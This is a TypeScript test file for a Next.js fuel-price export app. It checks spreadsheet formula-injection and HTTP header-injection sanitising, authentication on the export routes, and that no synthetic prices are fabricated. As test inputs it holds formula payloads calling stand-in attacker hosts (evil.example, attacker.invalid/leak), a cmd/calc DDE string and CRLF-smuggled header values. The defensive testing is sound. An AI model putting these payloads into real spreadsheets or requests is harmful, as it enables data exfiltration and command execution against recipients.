import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { describe, test, beforeEach } from 'node:test';
import { NextRequest } from 'next/server';
import * as XLSX from 'xlsx';
import {
  hashAdminPinScrypt,
  issueAdminSessionToken,
  resetRateLimitsForTesting,
} from '@/lib/adminSecurity';
import {
  sanitizeDownloadFilename,
  sanitizeSpreadsheetText,
  validateExportParameters,
} from '@/lib/spreadsheetSecurity';
import { parseAnpWorkbook } from '@/lib/anpWorkbookParser';
import { GET as getExportAnp, POST as postExportAnp } from '@/app/api/export-anp/route';
import { GET as getExportExcel, POST as postExportExcel } from '@/app/api/export-excel/route';
import { AUTH_SESSION_COOKIE, issueVerifiedSessionToken } from '@/lib/sessionCrypto';

describe('Task P0-4 — Fim de Preços Sintéticos (+0.02) e Blindagem de Exportações XLSX', () => {
  beforeEach(() => {
    resetRateLimitsForTesting();
    process.env.ALERT_ADMIN_PIN_HASH = hashAdminPinScrypt('847291');
    process.env.ADMIN_SESSION_SECRET = 'segredo-sessao-p0-4-verificacao-256bits';
  });

  test('1. parseAnpWorkbook e bot/extract_anp.py NÃO fabricam preço sintético (MS + 0.02) quando Três Lagoas está ausente', () => {
    const wb = XLSX.utils.book_new();
    const wsEstados = XLSX.utils.aoa_to_sheet([
      [
        'DATA INICIAL',
        'DATA FINAL',
        'REGIÃO',
        'ESTADO',
        'PRODUTO',
        'POSTOS',
        'UNID',
        'PREÇO MÉDIO',
        'DESVIO',
        'PREÇO MÍNIMO',
        'PREÇO MÁXIMO',
      ],
      [
        '2026-10-25',
        '2026-10-31',
        'CENTRO OESTE',
        'MATO GROSSO DO SUL',
        'OLEO DIESEL S10',
        33,
        'R$/l',
        7.36,
        0.21,
        7.09,
        7.99,
      ],
    ]);
    XLSX.utils.book_append_sheet(wb, wsEstados, 'ESTADOS');
    const buf = XLSX.write(wb, { type: 'buffer', bookType: 'xlsx' }) as Buffer;

    const parsed = parseAnpWorkbook(
      buf,
      'https://www.gov.br/anp/2026/resumo_semanal_lpc_2026_10_25.xlsx'
    );
    assert.ok(parsed.recordMS !== null, 'Deve extrair registro oficial de MS');
    assert.equal(parsed.recordMS?.preco_medio_revenda, 7.36);
    assert.equal(
      parsed.recordTL,
      null,
      'NÃO pode fabricar registro sintético de Três Lagoas quando ausente na planilha'
    );

    const botSrc = fs.readFileSync(path.resolve(process.cwd(), 'bot/extract_anp.py'), 'utf8');
    assert.equal(
      botSrc.includes('rec_ms["preco_medio_revenda"]) + 0.02'),
      false,
      'Fallback sintético +0.02 ainda encontrado em bot/extract_anp.py'
    );
  });

  test('2. Sanitização contra Spreadsheet Formula Injection (CWE-1236) e Header Injection (CWE-113)', () => {
    assert.equal(
      sanitizeSpreadsheetText('=HYPERLINK("http://evil.example","Clique")'),
      '\'=HYPERLINK("http://evil.example","Clique")'
    );
    assert.equal(sanitizeSpreadsheetText('  +cmd|"/C calc"!A0'), "'+cmd|\"/C calc\"!A0");
    assert.equal(sanitizeSpreadsheetText('-WEBSERVICE("http://evil")'), '\'-WEBSERVICE("http://evil")');
    assert.equal(sanitizeSpreadsheetText('@SUM(A1:A10)'), "'@SUM(A1:A10)");
    assert.equal(sanitizeSpreadsheetText('Eldorado Brasil Celulose'), 'Eldorado Brasil Celulose');

    const safeFile = sanitizeDownloadFilename('2026"\r\nSet-Cookie: hacked=1;.xlsx');
    assert.equal(safeFile.includes('\r'), false);
    assert.equal(safeFile.includes('\n'), false);
    assert.equal(safeFile.includes('"'), false);

    assert.equal(validateExportParameters({ ano: '2026"\r\nInjected:1' }).ok, false);
    assert.equal(validateExportParameters({ baseP0: -5 }).ok, false);
    assert.equal(validateExportParameters({ threshold: 0 }).ok, false);
    assert.equal(validateExportParameters({ ano: '2026', baseP0: 5.96, threshold: 8 }).ok, true);
  });

  test('3. Rotas /api/export-anp e /api/export-excel exigem autenticação, validam limites e neutralizam fórmulas no XLSX', async () => {
    // 1) Sem autenticação -> 401
    const unauthAnp = await getExportAnp(
      new NextRequest('http://localhost:3000/api/export-anp?ano=2026')
    );
    assert.equal(unauthAnp.status, 401);

    const unauthExcel = await getExportExcel(
      new NextRequest('http://localhost:3000/api/export-excel')
    );
    assert.equal(unauthExcel.status, 401);

    // 2) Autenticado (sessão 2FA), porém com parâmetros inválidos -> 400 / 413
    process.env.AUTH_SESSION_SECRET = 'segredo-teste-exportacoes-2fa-2026';
    delete process.env.SUPABASE_SERVICE_ROLE_KEY;
    const { token } = await issueVerifiedSessionToken({
      sub: 'admin-export-test',
      email: 'admin@casagrande.com.br',
      nome: 'Admin Export',
      role: 'ADMIN',
      canExport: true,
    });
    const cookieHeader = `${AUTH_SESSION_COOKIE}=${token}`;
    const badAnoRes = await getExportAnp(
      new NextRequest('http://localhost:3000/api/export-anp?ano=2026%0d%0aEvil:1', {
        headers: { cookie: cookieHeader },
      })
    );
    assert.equal(badAnoRes.status, 400);

    const badP0Res = await postExportExcel(
      new NextRequest('http://localhost:3000/api/export-excel', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          cookie: cookieHeader,
          host: 'localhost:3000',
          origin: 'http://localhost:3000',
        },
        body: JSON.stringify({ baseP0: -10 }),
      })
    );
    assert.equal(badP0Res.status, 400);

    const tooManyRowsRes = await postExportAnp(
      new NextRequest('http://localhost:3000/api/export-anp', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          cookie: cookieHeader,
          host: 'localhost:3000',
          origin: 'http://localhost:3000',
        },
        body: JSON.stringify({ anpHistory: new Array(305).fill({ year: 2026 }) }),
      })
    );
    assert.equal(tooManyRowsRes.status, 413);

    // 3) Exportação autenticada com tentativa de Formula Injection em `fase` e `cliente`
    const maliciousFormula = '=HYPERLINK("http://attacker.invalid/leak","Abrir")';
    const exportRes = await postExportExcel(
      new NextRequest('http://localhost:3000/api/export-excel', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          cookie: cookieHeader,
          host: 'localhost:3000',
          origin: 'http://localhost:3000',
        },
        body: JSON.stringify({
          baseP0: 5.96,
          cliente: '=WEBSERVICE("http://attacker.invalid")',
          fase: maliciousFormula,
          threshold: 8.0,
        }),
      })
    );
    assert.equal(exportRes.status, 200);
    const xlsxBuf = Buffer.from(await exportRes.arrayBuffer());
    const wb = XLSX.read(xlsxBuf, { type: 'buffer' });
    const wsBase = wb.Sheets['Base ANP 2026'];
    assert.ok(wsBase, 'Aba Base ANP 2026 deve existir');
    assert.equal(wsBase['B3']?.f, undefined, 'Célula B3 NÃO pode ser gravada como fórmula Excel!');
    assert.ok(
      String(wsBase['B3']?.v || '').startsWith("'=HYPERLINK"),
      `Valor de B3 deve estar escapado com apóstrofo, recebido: ${wsBase['B3']?.v}`
    );
  });
});
